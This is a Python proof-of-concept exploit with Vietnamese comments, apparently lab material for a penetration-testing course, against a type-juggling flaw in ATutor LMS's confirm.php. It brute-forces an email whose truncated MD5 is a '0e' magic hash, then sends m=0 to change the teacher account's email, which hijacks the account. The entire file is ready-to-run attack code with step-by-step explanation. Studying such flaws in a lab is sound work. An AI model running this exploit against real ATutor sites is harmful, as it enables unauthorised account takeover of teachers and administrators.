# Chay tu repo root:
# python ATutor/poc/chapter_03/poc_type_juggling.py
# Hoac tu thu muc POC:
# cd ATutor/poc/chapter_03
# python ATutor/poc/chapter_03/poc_type_juggling.py -t http://127.0.0.1:8009/ -i 1 -d "2026-12-26 11:57:53" -D offsec.local -p 5 --proxy http://127.0.0.1:8080
# Cac default target/id/date/domain khop voi ATutor Docker seed hien tai.

import re
import urllib.parse
import argparse
import time
import hashlib
import string
import itertools
import httpx


class Exploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')

        # Tạo HTTP client dùng chung cho cả quá trình exploit.
        # - http2=False: tắt HTTP/2 để tránh lỗi với Burp proxy
        # - timeout=30: giới hạn thời gian chờ mỗi request
        # - verify=False: tắt kiểm tra SSL (Burp dùng cert tự ký)
        # - proxy=proxy: đi qua Burp để quan sát request/response
        # - follow_redirects=False: KHÔNG tự động follow redirect,
        #   vì ta cần thấy HTTP 302 để biết exploit thành công
        self.session = httpx.Client(
            http2=False,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def brute_force(self, domain, id, creation_date, prefix_length):
        """
        Brute force email prefix sao cho:
            substr(md5(email + creation_date + id), 0, 10) == 0eDDDDDDDD

        Khi đó `$code == $m` với `$m = 0` (loose comparison) → true.
        """
        count = 0

        # Bộ ký tự dùng để sinh prefix: a-z + 0-9
        # string.ascii_lowercase = 'abcdefghijklmnopqrstuvwxyz'
        chars = string.ascii_lowercase + string.digits

        # itertools.product(chars, repeat=N):
        #   - Sinh mọi tổ hợp N ký tự từ `chars` (tích Descartes)
        #   - Có thứ tự, có lặp lại
        #   - Lazy evaluation: không tạo toàn bộ list trong RAM,
        #     chỉ sinh từng tuple khi vòng lặp cần
        # Ví dụ repeat=3, chars='ab' → ('a','a','a'), ('a','a','b'), ...
        # Với prefix_length=3, chars 36 ký tự → 36^3 = 46,656 tổ hợp
        for word in itertools.product(chars, repeat=int(prefix_length)):
            # word là tuple, ví dụ ('a','b','c')
            # join lại thành string 'abc'
            word = ''.join(word)

            # Ghép prefix + domain thành email
            email = f"{word}@{domain}"

            # Công thức server-side trong confirm.php:
            #   $code = substr(md5($e . $row['creation_date'] . $id), 0, 10);
            # Ta mô phỏng lại đúng công thức này:
            #   md5(email + creation_date + id) → lấy 10 ký tự đầu
            # .encode() vì hashlib.md5 cần bytes (Python 3)
            code = hashlib.md5(
                (email + creation_date + id).encode()
            ).hexdigest()[:10]

            # Magic hash: dạng 0e + toàn chữ số
            # regex `0+[eE]\d+$`:
            #   - 0+ : một hoặc nhiều số 0
            #   - [eE] : chữ e hoặc E (exponent)
            #   - \d+ : một hoặc nhiều chữ số
            #   - $ : hết chuỗi
            # Ví dụ khớp: '0e12345678', '00e8691400', '0E99999999'
            if re.match(r'0+[eE]\d+$', code):
                print(f"[+] Found a valid email! {email}")
                print(f"[+] Requests made: {count}")
                print(f"[+] Equivalent loose comparison: {code} == 0\n")
                return email, code, count

            count += 1

            # In tiến độ mỗi 10000 vòng để biết script còn chạy
            if count % 10000 == 0:
                print(f"[*] Tested {count} combinations...")

        # Hết tổ hợp mà không tìm thấy → trả về None
        return None, None, count

    def update_email(self, email, id, m=0):
        """
        Gửi GET /confirm.php?e=<email>&m=<m>&id=<id>
        - Thành công: server UPDATE email → header Location → HTTP 302
        - Thất bại: CONFIRM_BAD → HTTP 200
        """
        # Tạo URL với query string:
        #   e = magic email (attacker-controlled)
        #   m = 0 (attacker-controlled, khớp với $code dạng 0e...)
        #   id = member_id của teacher
        # quote(email) để encode các ký tự đặc biệt (@, ...)
        url = f"{self.url}/confirm.php?e={urllib.parse.quote(email)}&m={m}&id={id}"
        print(f"[*] Sending request: {url}")

        # Gửi request, KHÔNG follow redirect
        # → thấy được status 302 khi thành công
        res = self.session.get(url=url, follow_redirects=False)
        print(f"[*] Status code: {res.status_code}")

        # Server-side: nếu $code == $m (loose comparison) → true
        #   → UPDATE email → header('Location: users/index.php') → exit
        #   → HTTP 302
        # Nếu sai → CONFIRM_BAD → HTTP 200
        if res.status_code == 302:
            print(f"[+] Account hijacked with email {email}")
            print(f"[+] Location: {res.headers.get('Location')}")
            return True
        else:
            print(f"[-] Failed — response body (first 300 chars):")
            print(res.text[:300])
            return False


def main():
    parser = argparse.ArgumentParser(description="POC ATutor LMS Type Juggling Vulnerability")
    parser.add_argument(
        "-t", "--target", default="http://127.0.0.1:8009/",
        help="Target URL (default: http://127.0.0.1:8009/)",
    )
    parser.add_argument("-i", "--id", default="1", help="UserId (default: 1 = teacher)")
    parser.add_argument(
        "-d", "--date-time", default="2026-12-26 11:57:53",
        help="creation_date trong DB (default khop seed hien tai)",
    )
    parser.add_argument("-D", "--domain", default="offsec.local", help="Domain for magic email (default: offsec.local)")
    parser.add_argument("-p", "--prefix-length", default=5, help="Length of email prefix to brute force (default: 5)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = Exploit(args.target, args.proxy)

    # Bước 1: brute force magic email offline
    # Dựa vào creation_date của teacher (lấy từ DB)
    # và id (member_id của teacher)

    email, code, count = exploit_bot.brute_force(
        domain=args.domain,
        id=args.id,
        creation_date=args.date_time,
        prefix_length=args.prefix_length,
    )

    if email is None:
        print("[-] No magic email found. Try increasing --prefix-length")
        return

    # Bước 2: gửi request tới confirm.php với m=0
    # Magic hash 0eDDDDDDDD == 0 trong loose comparison
    # → điều kiện $code == $m đúng → UPDATE email teacher
    print(f"[*] Magic email: {email}")
    print(f"[*] Magic hash:  {code}")
    print(f"[*] Sending exploit request...\n")

    success = exploit_bot.update_email(email=email, id=args.id, m=0)

    if success:
        print(f"\n[+] Exploit successful!")
        print(f"[+] Teacher email changed to: {email}")
    else:
        print("[-] Exploit failed")


if __name__ == "__main__":
    main()
